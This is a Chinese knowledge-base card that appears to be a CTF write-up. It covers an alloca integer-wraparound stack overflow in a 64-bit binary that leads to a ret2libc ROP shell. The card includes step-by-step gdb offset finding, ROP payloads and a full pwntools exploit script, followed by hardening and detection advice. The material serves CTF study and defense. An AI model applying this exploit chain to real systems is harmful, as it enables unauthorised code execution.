---
id: binary-pwn-stack-alloca-int-wrap-huge-read-stack-overflow-rop
title: alloca 大小按 32 位回绕计算：buf[2]=0xffffffff 时 v8=buf[2]+0x20 得 0x1f、仅分配 0x30 字节，read 长度仍为 0xffffffff 导致栈溢出 ROP 泄 libc 后 system
type: scenario
domain: binary
path: binary/pwn/stack
technique: alloca-int-wrap-huge-read-stack-overflow-rop
tags:
- pwn
- stack-overflow
- integer-overflow
- alloca
- rop
- ret2libc
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1395
  verified_at: '2026-12-19T20:38:42+08:00'
  notes: 已对照原文与图 11-13 核对：v8=buf[2]+32 的 32 位回绕、alloca 0x30、read 长度 0xffffffff、0x400824 断点得 0x80 与偏移 0x7c、两阶段 ROP 与 exp 一致；dedup 候选为不同机制；无版本信息。
url: /docs/binary/pwn/stack/binary-pwn-stack-alloca-int-wrap-huge-read-stack-overflow-rop/
draft: false
kb_aliases:
- alloca 整数溢出
- alloca 大小回绕
- 0xffffffff 读入栈溢出
- v9[2]+32 回绕 0x1f
- alloca 0x30 读 0xffffffff
- 整数溢出栈溢出 ROP
---

## 一句话结论

一个 64 位程序先把 12 字节读进栈上 buf，校验 `*(int*)buf == 0x6E696B53` 且 `buf[1] == 1` 后，用 `v8 = buf[2] + 32; alloca(16 * ((v8 + 30) / 16));` 算栈分配大小，却仍按 `read(0, dest + 12, buf[2])` 把 `buf[2]` 当读入长度；把第三个 dword 设为 `0xffffffff`，32 位加法回绕得 `v8 = 0x1f`，`alloca` 只分到 0x30 字节，而 `read` 能读 `0xffffffff` 字节——形成巨大栈溢出，gdb 在 `shl rax,0x4` 后取 dest 算出到返回地址偏移 0x7c，ROP 先 `puts@got` 泄 libc 回 main，再 `system("/bin/sh")`。

## 原理

- **main 的真实逻辑**（原文 IDA 伪代码里的 `16 * ((&v6 + 3) >> 4)`、`alloca(32LL)` 是栈对齐的渲染）：
  ```c
  puts("welcome.....");
  v3 = alloca(32LL);                       // 栈上 buf
  read(0, buf, 0xCuLL);                    // 读 12 字节到 buf
  v9 = buf;
  if ( *buf != 0x6E696B53 || v9[1] != 1 ) { puts("some thing wrong"); }
  else {
      v8 = v9[2] + 32;                     // 32 位加法
      v4 = alloca(16 * ((v8 + 30) / 0x10));// 按回绕后的 v8 申请栈空间
      dest = ...;                          // 对齐后的新栈缓冲
      memcpy(dest, buf, 0xCuLL);
      read(0, dest + 12, v9[2]);           // 读入长度仍用原始 v9[2]
      handle_data();
  }
  ```
- **校验**：前 12 字节必须满足 `buf[0] = 0x6E696B53`（小端 "Ski n"，即 `p32(0x6E696B53)`）和 `buf[1] = 1`，第三个 dword 可任意控制。
- **整数回绕**：令 `v9[2] = 0xffffffff`（即 -1）→ `v8 = 0xffffffff + 0x20 = 0x1f`（mod 2^32，得 31）→ `alloca(16 * ((0x1f + 30) / 16)) = 16 * (61 / 16) = 16 * 3 = 0x30` 字节；但 `read(0, dest + 12, v9[2])` 的长度参数 `v9[2]` 为 `0xffffffff`（32 位无符号放大为 4GB）→ 实际读入不限，`dest` 之后一路覆盖 saved rbp 与返回地址。
- **汇编细节**（原文反汇编）：`mov eax, [rbp+v9]; mov eax, [rax+8]; add eax, 20h; mov [rbp+v8], eax` 后 `lea rdx,[rax+0Fh]; mov eax,10h; sub rax,1; add rax,rdx; mov esi,10h; div rsi; imul rax,10h; sub rsp,rax`——`sub rsp, rax` 即 alloca；`0x400824 shl rax, 4` 后 `0x400828 mov QWORD PTR [rbp-0x20], rax` 把对齐后的 `dest` 存入栈变量。
- **偏移怎么求**：gdb 在 `0x400824`（`shl rax, 0x4`）下断点，`si` 走完 `shl`，此时 `p $rbp - <rax>` = 0x80（例：`$rbp - 0x7ffcae731710 = 0x80`）；`read` 从 `dest + 12` 开始写，故覆盖返回地址的偏移 = `0x80 - 12 + 8 = 0x7c`。
- **ROP**：`pop rdi; ret`（例 `0x4008f3`）→ `puts@got` → `puts@plt` → `main`（`0x40074a`）先泄露 libc 并回到 main 再打一次；第二轮同偏移发 `pop rdi; binsh; system` 得 shell。

## 触发条件

- 64 位 ELF、Partial RELRO、No canary、NX、No PIE；`main` 中有 `alloca` 大小按用户可控 32 位量计算、`read` 长度仍用原值。
- 走 else 分支需前 12 字节中第一个 dword 等于 0x6E696B53、第二个 dword 等于 1；第三 dword 取 `0xffffffff`（或任意使其+0x20 回绕到小值的数）才能让 alloca 很小而 read 很大。
- 需要可稳定重入的入口（本卡是返回 `main`）来做两阶段 ROP；`handle_data()` 在 `read` 之后调用但不破坏溢出数据。

## 利用步骤

1. `checksec`/反编译确认保护与 `main`：两条 `alloca`、`v9[2] + 32`、`read(0, dest + 12, v9[2])`。
2. 构造 12 字节头：`p32(0x6E696B53) + p32(1) + p32(0xffffffff)`，在 `welcome.....` 提示后发送。
3. gdb 在 `0x400824`（`shl rax,0x4`）下断点，`c` 再 `si`，读 `$rbp - $rax`（例 0x80）→ 返回地址偏移 = `0x80 - 12 + 8 = 0x7c`。
4. 第一轮发 `b"a"*0x7c + p64(pop_rdi) + p64(puts_got) + p64(puts_plt) + p64(main)`；`recvuntil("\x7f")` 收 puts 地址，得 `libc_base`，`system` 与 `binsh` 地址。
5. 第二轮重复步骤 2 发同一个 12 字节头，再发 `b"a"*0x7c + p64(pop_rdi) + p64(binsh) + p64(system)`，`interactive()`。

## PoC

按原文 exp 精简重写（偏移/符号按实际 ELF 取，未执行）：

```python
from pwn import *
elf = ELF("./pwn"); libc = ELF("./libc.so.6")       # 按题目附带的 libc
p = process("./pwn")
pop_rdi = 0x4008f3
puts_got, puts_plt, main = elf.got["puts"], elf.plt["puts"], 0x40074a
hdr = p32(0x6E696B53) + p32(1) + p32(0xffffffff)

p.recvuntil(b"welcome.....\n"); p.send(hdr)
p.send(b"a"*0x7c + p64(pop_rdi) + p64(puts_got) + p64(puts_plt) + p64(main))
leak = u64(p.recvuntil(b"\x7f").ljust(8, b"\x00"))
libc_base = leak - libc.symbols["puts"]
binsh, system = libc_base + libc.search(b"/bin/sh\x00").next(), libc_base + libc.symbols["system"]

p.recvuntil(b"welcome.....\n"); p.send(hdr)
p.send(b"a"*0x7c + p64(pop_rdi) + p64(binsh) + p64(system))
p.interactive()
```

## 变体与关联

- 同属“长度/大小算错导致栈溢出”的卡：[[ctf-pwn-factory-stack-alloc-4n-write-8n-overflow-rop]]（alloca 按 ~4n 算却写 n 个 8 字节）、[[binary-pwn-stack-snprintf-return-length-read-overflow]]（snprintf 返回值当 read 长度）、[[binary-pwn-stack-i386-signed-length-bypass-uninit-leak-ecx-stack-pivot-rop]]（有符号比较绕过拿 0xFFFFFFFF 长度）、[[binary-pwn-signed-int-add-overflow-negative-check-bypass]]（有符号加回绕过校验）。
- 变体：`v9[2]` 换任意使 `+32` 回绕（或 `+0x1e` 除法截断）成小值的数；也可以 `v8` 直接由用户输入计算；偏移求法同理可在 `sub rsp, rax` 后的 `mov [rbp-x], rax` 处断。
- 边界：若 `alloca` 后 `read` 长度被截断为 `(v8+…)` 则溢出消失；No PIE 下才能直接 `pop rdi` 与 `puts@got`（若 PIE 需先漏基址）；`read` 长度极大时注意远端输入长度上限，不要真发 4GB。

## 检测与防御

- 代码审计：所有 `alloca`/`malloc`/`memcpy` 长度表达式检查 32 位整型回绕（`size + 固定偏移`、`(size + 30)/16*16` 一类）；`read`/`memcpy` 长度应与已分配大小一致，而不是原始用户值；对用户给的 size 做上界检查（`size <= 0x1000`）。
- 编译加固：开启 Canary、PIE、Full RELRO；用 `-fstack-clash-protection` / `-D_FORTIFY_SOURCE=2`；避免变长栈分配 `alloca`。
- 检测信号：`sub rsp, rax` 由不可信值计算、紧随 `read(..., edx=0xffffffff)` 一类模式；调试时 gdb 在 `shl rax,4` 断点求 dest 偏移是该场景通用套路。
